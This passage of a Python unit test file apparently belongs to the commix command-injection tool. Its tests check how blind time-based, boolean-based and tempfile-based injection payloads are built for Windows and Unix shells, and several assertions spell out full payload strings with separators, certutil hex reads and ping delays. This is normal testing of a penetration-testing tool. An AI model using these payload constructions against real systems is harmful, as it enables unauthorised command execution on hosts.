                  ("tfb.get_char", tfb_payloads.get_char(separator, "C:\\\\t.txt", 2, 126, 5, "GET"))]
        for name, payload in built:
          if not payload:
            continue
          for construct in self.POSIX_ONLY:
            self.assertNotIn(construct, payload,
                             name + " under " + repr(separator) + " carries " + repr(construct))
    finally:
      settings.TARGET_OS = was

  def test_the_character_is_compared_as_a_number(self):
    """
    'cmd.exe' compares strings by locale collation, so only a number can be bisected on - and the number is a byte, which is what the pool it is searched in holds.
    """
    from src.core.techniques.boolean_based import bb_payloads
    was = settings.TARGET_OS
    try:
      self._windows("&")
      settings.TIME_RELATED_ATTACK = False
      payload = bb_payloads.get_char("&", "ver", 2, 126)
      self.assertIn("[int](", payload)
      self.assertIn("UTF8.GetBytes", payload)
      # A '[char]' answers the code point, which past Latin-1 is a number no byte can be.
      self.assertNotIn("[char]", payload)
      self.assertTrue("GEQ" in payload or "EQU" in payload, "no numeric comparison")
    finally:
      settings.TARGET_OS = was

  def test_a_byte_read_back_is_still_unsigned_there(self):
    """
    The reading a Windows target answers with is a .NET 'int' from a byte, unsigned already - so it needs no bringing back into range, and must not be given one.
    """
    from src.core.techniques.boolean_based import bb_payloads
    was = settings.TARGET_OS
    try:
      self._windows("&")
      settings.TIME_RELATED_ATTACK = False
      payload = bb_payloads.get_char("&", "ver", 2, 195)
      self.assertNotIn("% 256", payload)
      self.assertIn("195", payload)
    finally:
      settings.TARGET_OS = was


class TheWindowsTimeBasedCharOracleReadsThroughCertutil(unittest.TestCase):
  """
  Proved live against a real Windows target: 'certutil -encodehex' never passes a raw caret
  through a cmd.exe variable, where 'set' corrupts one every time - see
  checks.windows_hex_byte_probe(). Measured live under '&', '&&', '|' and '||' with a clean,
  repeated delay/no-delay separation - '||' needed a base value ("a b c") that makes the target's
  own command fail first. Every separator runs the same stages and reads the byte as a token off the
  line whose offset it names, never through 'set'; the '&' family joins the stages, a pipe nests
  them. The empty separator could not be measured the same way: this sink takes the whole field as
  one argument.
  """
  AMPERSAND_FAMILY = ("&", "&&", "")
  PIPE_FAMILY = ("|", "||")

  def setUp(self):
    self.was = settings.TARGET_OS
    settings.TARGET_OS = settings.OS.WINDOWS

  def tearDown(self):
    settings.TARGET_OS = self.was

  def _char(self, separator, position=1, ordinal=0x4c, operator="-le", cmd="ver"):
    from src.core.techniques.time_based import tb_payloads
    return tb_payloads.get_char(separator, cmd, position, ordinal, 5, "GET", operator=operator)

  def test_every_separator_reads_through_certutil_not_powershell(self):
    for separator in self.AMPERSAND_FAMILY + self.PIPE_FAMILY:
      payload = self._char(separator)
      self.assertIn("certutil", payload, repr(separator))
      self.assertNotIn("powershell", payload, repr(separator))

  def test_the_byte_is_never_held_in_a_variable_raw(self):
    """
    Nothing is captured with 'set' on any separator: the token is compared where it is read.
    """
    for separator in self.AMPERSAND_FAMILY + self.PIPE_FAMILY:
      payload = self._char(separator)
      self.assertIn("-encodehex", payload, repr(separator))
      self.assertNotIn(" set ", payload, repr(separator))
      self.assertNotIn("set \"", payload, repr(separator))

  def test_the_comparison_is_the_two_digit_hex_form(self):
    for separator in ("&", "|"):
      self.assertIn(" GEQ 5e ", self._char(separator, ordinal=0x5e, operator="-le"), repr(separator))
      self.assertIn(" EQU 5e ", self._char(separator, ordinal=0x5e, operator="-ge"), repr(separator))

  def test_no_position_starts_a_loop_part_way_into_the_file(self):
    """
    'skip=' starts a loop at a line but reads every line after it as well, and a comparison made in
    the loop's body then holds for whichever of them satisfies it - so a position was read as the
    largest byte at its column over its own line and every later one. The line is picked by its
    offset instead, and the loop starts where the file does.
    """
    for separator in self.AMPERSAND_FAMILY + self.PIPE_FAMILY:
      for position in (1, 16, 17, 33, 40):
        self.assertNotIn("skip=", self._char(separator, position=position), repr(separator) + str(position))

  def test_the_byte_is_picked_by_its_line_offset_on_every_separator(self):
    for separator in self.AMPERSAND_FAMILY + self.PIPE_FAMILY:
      for position, token, offset in ((1, 2, "0000"), (8, 9, "0000"), (9, 10, "0000"), (16, 17, "0000"),
                                      (17, 2, "0010"), (33, 2, "0020"), (40, 9, "0020")):
        payload = self._char(separator, position=position)
        self.assertIn("\"tokens=1," + str(token) + "\"", payload, repr(separator) + str(position))
        self.assertIn("if %b EQU " + offset + " if %c GEQ 4c ", payload, repr(separator) + str(position))
        self.assertIn(" 10 >nul", payload, repr(separator) + str(position))

  def test_the_ampersand_family_is_one_chain_of_top_level_statements(self):
    for separator in self.AMPERSAND_FAMILY:
      payload = self._char(separator)
      self.assertEqual(payload.count("for /f"), 1, repr(separator))
      middle = payload[len(separator):-len(separator + "rem ")]
      self.assertEqual(middle.count("&"), 4, repr(separator))

  def test_the_stages_run_in_order_on_every_separator(self):
    for separator in self.AMPERSAND_FAMILY + self.PIPE_FAMILY:
      payload = self._char(separator)
      order = [payload.index(_) for _ in ("echo ", "-decodehex", ".cmd>", "-encodehex", "tokens=1,")]
      self.assertEqual(sorted(order), order, repr(separator))

  def test_only_the_leading_separator_is_the_one_under_test(self):
    """
    Every internal join past the leading separator is its family's plain one - '&' for '&&', a pipe
    for '|' and '||' - and the separator itself appears only leading and in the closing tail.
    """
    for separator in ("&&", "|", "||"):
      payload = self._char(separator)
      self.assertTrue(payload.startswith(separator), repr(separator))
      self.assertTrue(payload.endswith(separator + "rem "), repr(separator))
      middle = payload[len(separator):-len(separator + "rem ")]
      if separator == "&&":
        self.assertNotIn(separator, middle, repr(separator) + " reused internally: " + middle)
      else:
        self.assertNotIn("&", middle, repr(separator) + " chains with '&': " + middle)
        self.assertNotIn("||", middle, repr(separator) + " reused internally: " + middle)


class TheWindowsHexReadCarriesItsCommandWholeOnEverySeparator(unittest.TestCase):
  """
  The command a Windows time-based payload reads the output of used to be written into the
  payload inside a bracket, '(cmd /c COMMAND)>file': one bracket of its own ended that group
  early, so a command such as 'echo (x)' wrote nothing, and a caret was parsed twice, so 'a^^b'
  came back as 'ab'. It travels in hex inside a batch file now, which runs it once - on every
  separator, not only on a pipe. The count the read goes by is the size of the file it is read
  from, where it was the length of the text PowerShell made of the output: lines joined with a
  space and the last break dropped, a number no byte position corresponds to.
  """
  COMMANDS = ("whoami", "echo (x)", "echo a^^b", "echo A&echo B", "echo \"a&b\"", "echo %USERNAME%",
              "echo 1)&echo 2(")

  def setUp(self):
    self.was = settings.TARGET_OS
    settings.TARGET_OS = settings.OS.WINDOWS

  def tearDown(self):
    settings.TARGET_OS = self.was

  def _carried(self, payload):
    import binascii
    hexed = re.search(r"echo ([0-9a-f]+)>", payload).group(1)
    return binascii.unhexlify(hexed).decode("utf8")

  def test_the_command_is_carried_exactly_by_the_hex_read(self):
    from src.core.techniques.time_based import tb_payloads
    for separator in ("&", "&&", "", "|", "||"):
      for cmd in self.COMMANDS:
        lines = self._carried(tb_payloads.get_char(separator, cmd, 1, 0x4c, 5, "GET")).split("\r\n")
        self.assertEqual(cmd, lines[2], repr(separator) + repr(cmd))
        self.assertEqual("@exit /b", lines[1])

  def test_the_command_is_carried_exactly_by_the_length_read(self):
    from src.core.techniques.time_based import tb_payloads
    for separator in ("&", "&&", "", "|", "||"):
      for cmd in self.COMMANDS:
        lines = self._carried(tb_payloads.get_length(separator, cmd, 5, 5, "GET")).split("\r\n")
        self.assertEqual(cmd, lines[2], repr(separator) + repr(cmd))

  def test_the_command_never_appears_in_the_payload_itself(self):
    from src.core.techniques.time_based import tb_payloads
    for separator in ("&", "&&", "", "|", "||"):
      for cmd in ("echo (x)", "echo a^^b"):
        for payload in (tb_payloads.get_char(separator, cmd, 1, 0x4c, 5, "GET"), tb_payloads.get_length(separator, cmd, 5, 5, "GET")):
          self.assertNotIn(cmd, payload, repr(separator) + repr(cmd))
          self.assertNotIn("(cmd /c", payload, repr(separator))

  def test_the_length_is_the_size_of_the_file_the_bytes_are_read_from(self):
    from src.core.techniques.time_based import tb_payloads
    for separator in ("&", "&&", "", "|", "||"):
      payload = tb_payloads.get_length(separator, "ver", 40, 5, "GET")
      written = re.search(r"\.cmd>(%temp%\\\w+\.tmp)", payload).group(1)
      self.assertIn("for %f in (" + written + ") do cmd /c if %~zf GEQ 40 ", payload, repr(separator))
      self.assertNotIn("powershell", payload, repr(separator))
      read = tb_payloads.get_char(separator, "ver", 1, 0x4c, 5, "GET")
      self.assertIn("-encodehex -f %temp%\\", read)

  def test_the_length_probe_is_chained_in_its_own_family(self):
    from src.core.techniques.time_based import tb_payloads
    for separator in ("&", "&&", ""):
      payload = tb_payloads.get_length(separator, "ver", 40, 5, "GET")
      self.assertNotIn("|", payload, repr(separator))
    for separator in ("|", "||"):
      payload = tb_payloads.get_length(separator, "ver", 40, 5, "GET")
      self.assertNotIn("&", payload, repr(separator))
      self.assertTrue(payload.startswith(separator) and payload.endswith(separator + "rem "), repr(separator))

  def test_the_command_is_handed_to_the_length_read_as_it_is(self):
    from src.core.controller import execution
    self.assertEqual(("ver", "ver"), execution.windows_transform_cmd("ver", settings.INJECTION_TECHNIQUE.TIME_BASED, False))

  def test_the_output_comes_back_without_the_carriage_returns_and_the_closing_break(self):
    from src.core.controller import injector
    self.assertEqual("\nMicrosoft Windows [Version 6.1.7601]", injector.as_written("\r\nMicrosoft Windows [Version 6.1.7601]\r\n"))
    self.assertEqual("a\nb", injector.as_written("a\r\nb\r\n\r\n"))
    self.assertEqual("  x ", injector.as_written("  x \r\n"))
    self.assertEqual("", injector.as_written("\r\n"))


class TheWindowsPipeFamilyRunsItsStagesOnAPipe(unittest.TestCase):
  """
  Measured live against a real Windows target under '|' and '||': a nested 'for /f' runs once per
  line its command prints, so each stage is piped into an 'echo' to hand over exactly one; the
  command reaches the target in hex inside a batch file that runs it once, unparsed; and the byte
  is picked by the offset 'certutil' writes in front of each line, since 'skip=' reads every line
  after the one it starts on. Twelve commands - operators, quotes, brackets, carets, '%' - came
  back byte for byte as the '&' family writes them, and true/false delays separated cleanly.
  """
  def setUp(self):
    self.was = settings.TARGET_OS
    settings.TARGET_OS = settings.OS.WINDOWS

  def tearDown(self):
    settings.TARGET_OS = self.was

  def _built(self, separator, cmd="whoami"):
    from src.core.techniques.time_based import tb_payloads
    from src.core.techniques.tempfile_based import tfb_payloads
    built = {
      "tb.get_char": tb_payloads.get_char(separator, cmd, 1, 0x4c, 5, "GET"),
      "tfb.decision": tfb_payloads.decision(separator, 6, "MARKER", "out.txt", 5, "GET"),
      "tfb.decision_alter_interpreter": tfb_payloads.decision_alter_interpreter(separator, 6, "MARKER", "out.txt", 5, "GET"),
      "tfb.cmd_execution": tfb_payloads.cmd_execution(separator, cmd, 6, "out.txt", 5, "GET"),
      "tfb.cmd_execution_alter_interpreter": tfb_payloads.cmd_execution_alter_interpreter(separator, cmd, 6, "out.txt", 5, "GET"),
    }
    if separator == "||":
      built["tfb.oracle_decision"] = tfb_payloads.oracle_decision(separator, "MARKER", 6, "out.txt")
    return built

  def _carried(self, payload):
    import binascii
    hexed = re.search(r"echo ([0-9a-f]+)>", payload).group(1)
    return binascii.unhexlify(hexed).decode("utf8")

  def test_no_stage_reaches_for_the_ampersand(self):
    for separator in ("|", "||"):
      for name, payload in self._built(separator).items():
        self.assertTrue(payload, name)
        self.assertNotIn("&", payload, name + " under " + repr(separator))
        self.assertTrue(payload.startswith(separator) and payload.endswith(separator + "rem "), name)

  def test_every_stage_hands_the_next_one_a_line(self):
    for separator in ("|", "||"):
      for name, payload in self._built(separator).items():
        stages = re.findall(r"for /f %z in \('cmd /c \"(.*?)\|echo \.\"'\) do ", payload)
        self.assertGreaterEqual(len(stages), 3, name)
        # A double quote inside a stage would close the quoting that keeps its operators away from the outer parse.
        for stage in stages:
          self.assertNotIn("\"", stage, name)

  def test_the_command_is_carried_exactly_and_run_once(self):
    for cmd in ("whoami", "echo A&echo B", "echo \"a&b\"", "echo (x)", "echo %USERNAME%", "echo a^^b",
                "powershell.exe -NoProfile -InputFormat none write-host ($PSVersionTable.PSVersion.ToString(2))"):
      batch = self._carried(self._built("|", cmd)["tb.get_char"])
      lines = batch.split("\r\n")
      self.assertEqual(cmd, lines[2], repr(cmd))
      self.assertIn("skip=2", lines[0])
      self.assertIn("@cmd /c %%x", lines[0])
      self.assertEqual("@exit /b", lines[1])

  def test_the_stages_run_in_order(self):
    payload = self._built("|")["tb.get_char"]
    order = [payload.index(_) for _ in ("echo ", "-decodehex", ".cmd>", "-encodehex", "tokens=1,")]
    self.assertEqual(sorted(order), order)

  def test_the_byte_is_picked_by_its_line_offset(self):
    from src.core.techniques.time_based import tb_payloads
    for position, tokens, offset in ((1, 2, "0000"), (16, 17, "0000"), (17, 2, "0010"), (33, 2, "0020"), (40, 9, "0020")):
      payload = tb_payloads.get_char("|", "whoami", position, 0x4c, 5, "GET")
      self.assertIn("\"tokens=1," + str(tokens) + "\"", payload, str(position))
      self.assertIn("if %b EQU " + offset + " if %c GEQ 4c ", payload, str(position))
      self.assertNotIn("skip=", payload.split("-encodehex")[-1], str(position))
      self.assertIn(" 10 >nul", payload)

  def test_the_ampersand_family_is_built_as_before(self):
    from src.core.techniques.tempfile_based import tfb_payloads
    read = "powershell.exe -InputFormat none write-host ([Text.Encoding]::UTF8.GetBytes(" + tfb_payloads.windows_file_text("out.txt") + ")).length"
    for separator in ("&", "&&", ""):
      self.assertEqual(separator + "powershell.exe Set-Content out.txt 'MARKER'&" +
                       "for /f \"tokens=* eol=\" %i in ('cmd /c \"" + read + "\"') do cmd /c if %i EQU 6 ping -n 6 127.0.0.1 >nul&rem ",
                       tfb_payloads.decision(separator, 6, "MARKER", "out.txt", 5, "GET"), repr(separator))


class TheTempfileBasedCharOracleReadsThroughForF(unittest.TestCase):
  """
  Proved live against a real Windows target under '&', '&&', '|' and '||': the file this
  technique's own 'cmd_execution()' writes already holds one decimal number per character, which
  carries no meaning to cmd.exe at all - no caret-through-'set' hazard to read around the way
  tb_payloads.get_char() does, so the FOR variable is compared directly in its own loop body, no
  second 'for /f' or extra file needed. See checks.windows_token_probe(). The empty separator
  covers every value 'windows_separator()' can return but rests on reasoning, not a live run -
  no sink seen so far has a shape to inject through it at all.
  """
  def setUp(self):
    self.was = settings.TARGET_OS
    settings.TARGET_OS = settings.OS.WINDOWS

  def tearDown(self):
    settings.TARGET_OS = self.was

  def test_every_separator_reads_through_for_f_not_powershell(self):
    from src.core.techniques.tempfile_based import tfb_payloads
    for separator in ("&", "&&", "|", "||", ""):
      payload = tfb_payloads.get_char(separator, "C:\\t.txt", 3, 108, 5, "GET")
      self.assertIn("for /f", payload, repr(separator))
      self.assertNotIn("powershell", payload, repr(separator))

  def test_the_token_asked_for_is_the_position_itself(self):
    """
    'tokens=N' already is 1-indexed exactly the way a character position is, so the position
    reaches the payload unmodified - no "-1" the way an array index would need.
    """
    from src.core.techniques.tempfile_based import tfb_payloads
    payload = tfb_payloads.get_char("&", "C:\\t.txt", 7, 108, 5, "GET")
    self.assertIn("tokens=7", payload)

  def test_no_second_for_f_or_extra_variable_is_needed(self):
    """
    Unlike the certutil-based oracle, a decimal digit has nothing a second pass of cmd.exe's own
    re-expansion could corrupt - so there is exactly one 'for /f', no 'set' and no temp file of
    this payload's own.
    """
    from src.core.techniques.tempfile_based import tfb_payloads
    payload = tfb_payloads.get_char("&", "C:\\t.txt", 3, 108, 5, "GET")
    self.assertEqual(payload.count("for /f"), 1)
    self.assertNotIn(" set ", payload)
    self.assertNotIn("certutil", payload)
    self.assertNotIn("%temp%", payload)


class OdIsAskedThePortableWay(unittest.TestCase):
  """
  Stood in for as well: the byte counts are read with 'od', and the only 'od' this suite can run is
  the one on the machine running it. What keeps the others answering is asking in the form POSIX
  defines, so that is what is pinned - a busybox or BSD 'od' refuses a spelling only GNU accepts.
  """
  # POSIX od: -A, -j, -N, -t, -v, with type specifiers a c d f o u x and an optional byte count.
  POSIX_TYPES = tuple("acdfoux")

  def _invocations(self):
    root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    found = []
    for where, _, names in os.walk(os.path.join(root, "src")):
      if "thirdparty" in where.split(os.sep):
        continue
      for name in names:
        if not name.endswith(".py"):
          continue
        with open(os.path.join(where, name)) as handle:
          for line in handle:
            # Everything the invocation is given, not just its first flag: the options are
            # parted by operands ('-t u1'), which a run of flags alone stops at.
            for match in re.finditer(r"\bod(\s+-[^\"']*)", line):
              found.append((name, match.group(0)))
    return found

  def test_the_scan_finds_the_invocations(self):
    self.assertGreater(len(self._invocations()), 2, "nothing found to check")

  def test_every_option_is_one_posix_defines(self):
    strayed = []
    for name, invocation in self._invocations():
      for flag in re.findall(r"-([A-Za-z])", invocation):
        if flag not in ("A", "j", "N", "t", "v"):
          strayed.append(name + ": " + invocation)
    self.assertEqual([], strayed)

  def test_no_long_option_is_used(self):
    """
    '--format' and friends are GNU's own; a busybox or BSD 'od' takes the short forms alone.
    """
    for name, invocation in self._invocations():
      self.assertNotIn("--", invocation, name + ": " + invocation)

  def test_every_type_is_one_posix_defines(self):
    strayed = []
    for name, invocation in self._invocations():
      for spec in re.findall(r"-t\s*([A-Za-z])", invocation):
        if spec not in self.POSIX_TYPES:
          strayed.append(name + ": " + invocation)
    self.assertEqual([], strayed)

  def test_the_count_is_read_without_relying_on_its_padding(self):
    """
    busybox pads a byte count to a narrower width than GNU does, so the reading is taken by word
    splitting rather than by position - which a quoted substitution would take away.
    """
    from src.core.techniques.boolean_based import bb_payloads
    stage_exploitation(settings.PIPE_SEPARATOR)
    settings.EXPLOITATION_PHASE = True
    settings.BOOLEAN_PRINTED_STATE = False
    payload = bb_payloads.get_char(settings.PIPE_SEPARATOR, "id", 2, 126)
    self.assertIn("od -A n -t u1", payload)
    self.assertNotIn("\"$(printf '%s'", payload.replace("\"$(printf '%s' \\\"", ""))

# eof

class ArithmeticIsOpenedOnce(unittest.TestCase):
  """
  An arithmetic expansion holding another one is not parsed alike everywhere: a dash of the age
  shipped with older distributions stops at the first '))' and calls the rest a syntax error. From
  commix's side that is indistinguishable from a target that did not answer - the delay simply never
  arrives - so every character comes back unread with nothing to say why.
  """

  def test_the_reading_has_a_form_that_goes_inside_one(self):
    from src.core.controller import checks
    term = checks.byte_ordinal_term("${X}")
    self.assertTrue(term.startswith("("), term)
    self.assertNotIn("$((", term)
    # It is the same reading, only without an expansion of its own around it.
    self.assertIn(term, checks.byte_ordinal("${X}"))

  def test_no_delay_is_scaled_by_a_nested_expansion(self):
    from src.core.techniques.time_based import tb_payloads
    from src.core.techniques.tempfile_based import tfb_payloads
    nested = []
    for separator in SEPARATORS:
      stage_exploitation(separator)
      settings.EXPLOITATION_PHASE = True
      settings.TIME_RELATED_ATTACK = True
      for name, payload in (("tb.get_char", tb_payloads.get_char(separator, "id", 2, 126, 5, "GET")),
                            ("tb.get_length", tb_payloads.get_length(separator, "id", 1, 5, "GET")),
                            ("tfb.get_char", tfb_payloads.get_char(separator, "/tmp/f", 2, 126, 5, "GET"))):
        if not payload:
          continue
        depth = 0
        index = 0
        while index < len(payload):
          if payload.startswith("$((", index):
            depth += 1
            if depth > 1:
              nested.append(name + " under " + repr(separator))
              break
            index += 3
          elif payload.startswith("))", index) and depth:
            depth -= 1
            index += 2
          else:
            index += 1
    self.assertEqual([], nested)

# eof

class BytesAreReadByByte(unittest.TestCase):
  """
  A byte read off the created file is read by byte position, not by character, and not by line.

  'cut -b' counted bytes but answered once per line of the file, so on an output of more than one
  it gave another line's byte and nothing at all for a line shorter than the position asked for -
  which is why the file used to be joined into one line before any of it was read. Indexed by awk
  instead, with the locale pinned to the byte one, a newline is a position like any other and a
  byte that is not valid UTF-8 is still the byte that was written.
  """
  def _reader(self):
    from src.core.techniques.tempfile_based import tfb_payloads
    settings.TARGET_OS = settings.OS.UNIX
    return tfb_payloads.oracle_get_char(";", "/tmp/o.txt", 6, 65)

  def test_the_file_is_indexed_by_byte_and_not_by_line(self):
    reader = self._reader()
    self.assertIn("substr(ARGV[1],6,1)", reader)
    self.assertIn(settings.BYTE_LOCALE, reader)
    for per_line in ("cut -b", "cut -c"):
      self.assertNotIn(per_line, reader, "a file byte is read a line at a time: " + per_line)

  @unittest.skipUnless(os.path.exists("/usr/bin/awk") or os.path.exists("/bin/awk"), "needs awk")
  def test_the_reading_answers_a_high_byte_a_utf8_locale_rejects(self):
    import subprocess
    environment = {"LC_ALL": "en_US.UTF-8", "PATH": os.environ.get("PATH", "/bin:/usr/bin")}
    for position, expected in ((1, "120"), (2, "195"), (3, "121")):
      command = ("LC_ALL=C awk 'BEGIN{print((substr(ARGV[1]," + str(position) +
                 ",1))(\"X\"))}' \"$(printf 'x\\303y')\" | LC_ALL=C od -An -tu1")
      got = subprocess.run(command, shell=True, env=environment, stdout=subprocess.PIPE,
                           stderr=subprocess.DEVNULL).stdout.decode().split()
      # The byte at the position, before the letter concatenated onto it to keep a newline readable.
      self.assertEqual(expected, got[0] if got else "none", "byte at position " + str(position))

# eof

class FileOracleLengthIsBytes(unittest.TestCase):
  """
  The file oracle reads a character by byte position, so the length it searches has to be a byte
  count too. A shell counting characters makes the two disagree on where the output ends, and the
  trailing bytes of a non-ASCII output - counted as one character, read as two - go unread.

  CRLF is left out: its '\r' glues onto the end of whatever precedes it rather than acting as
  whitespace, which boolean-based's own printed-marker construct cannot survive - see
  bb_payloads._supported().
  """
  SEPARATORS = (";", "&&", "\n")

  def _length_payload(self, separator):
    stage_exploitation(separator)
    settings.BOOLEAN_PRINTED_STATE = False
    from src.core.techniques.tempfile_based import tfb_payloads
    return tfb_payloads.oracle_get_length(separator, "/tmp/F.txt", 5)

  def test_the_length_is_counted_in_bytes(self):
    for separator in self.SEPARATORS:
      payload = self._length_payload(separator)
      self.assertTrue(payload, "no length payload under " + repr(separator))
      self.assertIn(settings.BYTE_LOCALE, payload,
                    "length counted in the target's own locale under " + repr(separator))

  def test_pinning_the_locale_adds_no_foreign_separator(self):
    for separator in self.SEPARATORS:
      payload = self._length_payload(separator)
      used = set(payload) & set(";&|\n\r")
      self.assertEqual(set(separator) & set(";&|\n\r"), used,
                       repr(separator) + " also uses " + str(sorted(used)))

  @unittest.skipUnless(os.path.exists("/bin/bash"), "needs bash for the character-counting case")
  def test_a_non_ascii_length_is_counted_whole(self):
    import subprocess, tempfile
    # 'cafe' with an accent: four characters, five bytes - the reading needs the byte count.
    with tempfile.NamedTemporaryFile(delete=False) as handle:
      handle.write(b"caf\xc3\xa9\n")
      name = handle.name
    try:
      environment = {"LC_ALL": "en_US.UTF-8", "PATH": os.environ.get("PATH", "/bin:/usr/bin")}
      script = settings.BYTE_LOCALE + "; V=$(cat " + name + "); [ ${#V} -ge 5 ] && echo yes || echo no"
      got = subprocess.run(["/bin/bash", "-c", script], env=environment,
                           stdout=subprocess.PIPE).stdout.decode().strip()
      self.assertEqual("yes", got, "the fifth byte was not counted")
    finally:
      os.unlink(name)

# eof

class ResultsBasedReadsTheOutputAsItWasPrinted(unittest.TestCase):
  """
  What the target printed is what the run reports. Handed straight to 'echo' the output is split
  into words and joined back with one space each, so runs of whitespace collapse and the ends are
  dropped - and 'echo' reads the backslashes of what is left. Quoting alone is no answer: the
  newlines then survive too, and a sink handing back only the last line of what it ran answers
  with nothing at all.
  """
  def setUp(self):
    from src.core.techniques.results_based import rb_payloads
    self.rb_payloads = rb_payloads
    self._state = (settings.TARGET_OS, settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX,
                   settings.RESULTS_BASED_EXACT_OUTPUT, dict(settings.TAMPER_SCRIPTS))
    settings.TARGET_OS = settings.OS.UNIX
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = "$(", ")"
    settings.RESULTS_BASED_EXACT_OUTPUT = True
    for name in settings.TAMPER_SCRIPTS:
      settings.TAMPER_SCRIPTS[name] = False

  def tearDown(self):
    (settings.TARGET_OS, settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX,
     settings.RESULTS_BASED_EXACT_OUTPUT, scripts) = self._state
    settings.TAMPER_SCRIPTS.update(scripts)

  def payload(self):
    return self.rb_payloads.cmd_execution(";", "TAG", "ls /")

  def test_the_output_is_written_a_byte_at_a_time(self):
    # 'echo' reads the backslashes of what it is handed and the leading '-n'/'-e' of it as options
    # of its own; a format with the output as its argument reads neither.
    payload = self.payload()
    self.assertIn("printf TAG", payload)
    self.assertIn("%s", payload)

  def test_the_newlines_are_replaced_before_the_page_can_lose_them(self):
    self.assertIn("gsub(/" + settings.END_LINE.ESCAPED_LF + "/,OFS,ARGV[1])", self.payload())

  def test_the_output_goes_in_quoted_and_the_markers_do_not(self):
    # A script that writes the payload out differently puts its own characters inside the markers
    # too, and those are stripped only where the shell still reads them.
    payload = self.payload()
    self.assertIn('%s' + settings.CMD_SUB_PREFIX + 'printf TAG' + settings.CMD_SUB_SUFFIX + 'TAG', payload)
    self.assertIn('"' + settings.CMD_SUB_PREFIX + 'LC_ALL=C awk', payload)

  def test_a_substitution_that_cannot_nest_reads_it_the_plain_way(self):
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = "`", "`"
    payload = self.payload()
    self.assertIn(checks.print_marker("TAG"), payload)
    self.assertNotIn("awk", payload)

  def test_a_script_rewriting_the_payload_reads_it_the_plain_way(self):
    # Six of them take the nesting apart and one turns it into a command that waits, so where any
    # is in effect the output goes in as it always did - a collapsed answer, not no answer.
    settings.TAMPER_SCRIPTS["space2ifs"] = True
    payload = self.payload()
    self.assertIn(checks.print_marker("TAG"), payload)
    self.assertNotIn("awk", payload)

  def test_a_target_without_the_tool_reads_it_the_plain_way(self):
    settings.RESULTS_BASED_EXACT_OUTPUT = False
    self.assertNotIn("awk", self.payload())

class TheInterpreterIsHandedTheOutputNotAProgramMadeOfIt(unittest.TestCase):
  """
  The output used to be written into the program the interpreter was given to run, inside a quoted
  string there - so a quote of the output's own closed that string early and the interpreter
  answered with a syntax error instead of with the command's output. Silently: the run reported
  nothing at all for a command that had worked.
  """
  def setUp(self):
    self._state = (settings.TARGET_OS, settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX,
                   list(settings.WHITESPACES))
    settings.TARGET_OS = settings.OS.UNIX
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = settings.NESTING_SUBSTITUTION
    settings.WHITESPACES = [settings.SINGLE_WHITESPACE]

  def tearDown(self):
    (settings.TARGET_OS, settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX,
     settings.WHITESPACES) = self._state

  def _built(self):
    from src.core.techniques.results_based import rb_payloads
    from src.core.techniques.file_based import fb_payloads
    return {
      "rb_payloads": rb_payloads.cmd_execution_alter_interpreter(";", "MARKER", "echo Hello"),
      "fb_payloads": fb_payloads.cmd_execution_alter_interpreter(";", "echo Hello", "out.txt"),
    }

  def test_the_output_arrives_as_an_argument(self):
    for name, payload in self._built().items():
      self.assertIn("sys.argv[1]", payload, name + " does not read the output as an argument")

  def test_no_substitution_is_left_inside_a_string_the_interpreter_parses(self):
    for name, payload in self._built().items():
      self.assertNotIn("'" + settings.CMD_SUB_PREFIX, payload,
                       name + " still writes the output into a quoted string of the program")

  def test_the_command_is_still_run(self):
    for name, payload in self._built().items():
      self.assertIn(settings.CMD_SUB_PREFIX + "echo Hello" + settings.CMD_SUB_SUFFIX, payload, name)

class EachPayloadPrintsWithOneCommand(unittest.TestCase):
  """
  A payload prints with 'printf' or with 'echo', never both: a filter refusing either name would
  otherwise refuse the payload over a word the other half did not need. 'printf' is the default,
  since it prints its arguments as they are; the tamper script trading it for 'echo' turns every
  payload to 'echo' at once. Every POSIX builder is built here under every separator, both ways.
  """
  MODULES = ("results_based.rb_payloads", "time_based.tb_payloads", "boolean_based.bb_payloads",
             "file_based.fb_payloads", "tempfile_based.tfb_payloads")
  ARGS = {"separator": ";", "TAG": "TAG", "cmd": "id", "OUTPUT_TEXTFILE": "/tmp/X.txt", "timesec": 2,
          "http_request_method": "GET", "output_length": 3, "j": 3, "num_of_chars": 1,
          "ascii_char": 65, "tag_length": 3, "randvcalc": 5, "holds": True, "candidate_length": 3}

  def setUp(self):
    self._kept = (settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX, settings.TARGET_OS,
                  settings.PRINT_WITH_ECHO, settings.RESULTS_BASED_EXACT_OUTPUT)
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = "$(", ")"
    settings.TARGET_OS = settings.OS.UNIX

  def tearDown(self):
    (settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX, settings.TARGET_OS,
     settings.PRINT_WITH_ECHO, settings.RESULTS_BASED_EXACT_OUTPUT) = self._kept

  def _payloads(self):
    for name in self.MODULES:
      module = importlib.import_module("src.core.techniques." + name)
      for function_name, function in inspect.getmembers(module, inspect.isfunction):
        if function.__module__ != module.__name__ or function_name.startswith("_"):
          continue
        # The alternative interpreter's payloads hand the output to Python, not to a printing command.
        if "alter_interpreter" in function_name:
          continue
        for separator in (";", "&", "&&", "|", "||", "\n"):
          values = dict(self.ARGS, separator=separator)
          try:
            payload = function(*[values.get(p, 1) for p in inspect.signature(function).parameters])
          except Exception:
            continue
          if isinstance(payload, str) and payload:
            yield name + "." + function_name + " " + repr(separator), payload

  def _mixed(self):
    return [where for where, payload in self._payloads()
            if re.search(r"\becho\b", payload) and re.search(r"\bprintf\b", payload)]

  def test_no_payload_mixes_the_two_by_default(self):
    for exact in (False, True):
      settings.RESULTS_BASED_EXACT_OUTPUT = exact
      settings.PRINT_WITH_ECHO = False
      self.assertEqual([], self._mixed())

  def test_no_payload_mixes_the_two_where_echo_is_asked_for(self):
    settings.PRINT_WITH_ECHO = True
    self.assertEqual([], self._mixed())

  def test_the_payloads_that_print_say_printf_by_default_and_echo_when_asked(self):
    from src.core.techniques.results_based import rb_payloads
    settings.RESULTS_BASED_EXACT_OUTPUT = False
    settings.PRINT_WITH_ECHO = False
